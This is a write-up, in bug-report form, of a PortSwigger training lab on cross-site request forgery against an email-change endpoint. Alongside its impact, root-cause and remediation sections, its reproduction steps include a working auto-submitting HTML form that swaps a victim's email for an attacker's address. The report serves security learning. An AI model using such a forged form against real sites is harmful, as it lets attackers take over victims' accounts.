# Cross-Site Request Forgery with No Defenses

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** CSRF vulnerability with no defenses
- **Difficulty:** Apprentice
- **Category:** Cross-Site Request Forgery
- **Vulnerability:** CSRF
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/csrf/lab-no-defenses

**CVSS 3.1:** `AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N` — **6.5 Medium**

**Evidence:** [request](../evidence/lab-10-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The email change function is vulnerable to Cross-Site Request Forgery.

The request that changes the account email contains no anti-CSRF token and no other protection.

An attacker can host a page that automatically submits the change-email request on behalf of a logged-in victim.

---

## 2. Steps to Reproduce

### Step 1: Capture the Email Change Request

Log in as the test user and change the email address.

Capture the request in Burp Suite:

    POST /my-account/change-email HTTP/2
    Content-Type: application/x-www-form-urlencoded

    email=test@example.com

No CSRF token is present in the request.

### Step 2: Build the Exploit Page

Create an HTML page that auto-submits the request:

    <form action="https://LAB/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@example.com">
    </form>
    <script>document.forms[0].submit();</script>

### Step 3: Deliver the Exploit

Host the page on the exploit server and deliver it to the victim.

The victim's browser submits the request with the victim's session cookie.

### Step 4: Verify the Result

The victim's email address is changed to the attacker-controlled value.

The lab displays the solved confirmation.

---

## 3. Expected Behavior

State-changing requests should be protected against forgery, for example with a CSRF token and SameSite cookies.

---

## 4. Observed Behavior

The change-email endpoint accepts requests from any origin and does not require a token.

---

## 5. Security Impact

### Confirmed Impact

An attacker can change a victim's email address without the victim's knowledge.

### Potential Impact

Account takeover if the email change is used to reset the password.

---

## 6. Root Cause

The application relies only on the session cookie to authorize a state-changing request and does not verify that the request originated from the application.

---

## 7. Remediation

1. Require a CSRF token on all state-changing requests.
2. Set session cookies with `SameSite=Lax` or `SameSite=Strict`.
3. Validate the `Origin` / `Referer` header where appropriate.
4. Require re-authentication for sensitive actions such as email changes.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- CSRF abuses the victim's existing session.
- A request with no token and no origin check is a strong CSRF signal.
- SameSite cookies and CSRF tokens are the main defenses.
- Sensitive actions should require confirmation or re-authentication.

---

## 10. References

- [PortSwigger: CSRF](https://portswigger.net/web-security/csrf)
- [OWASP: CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
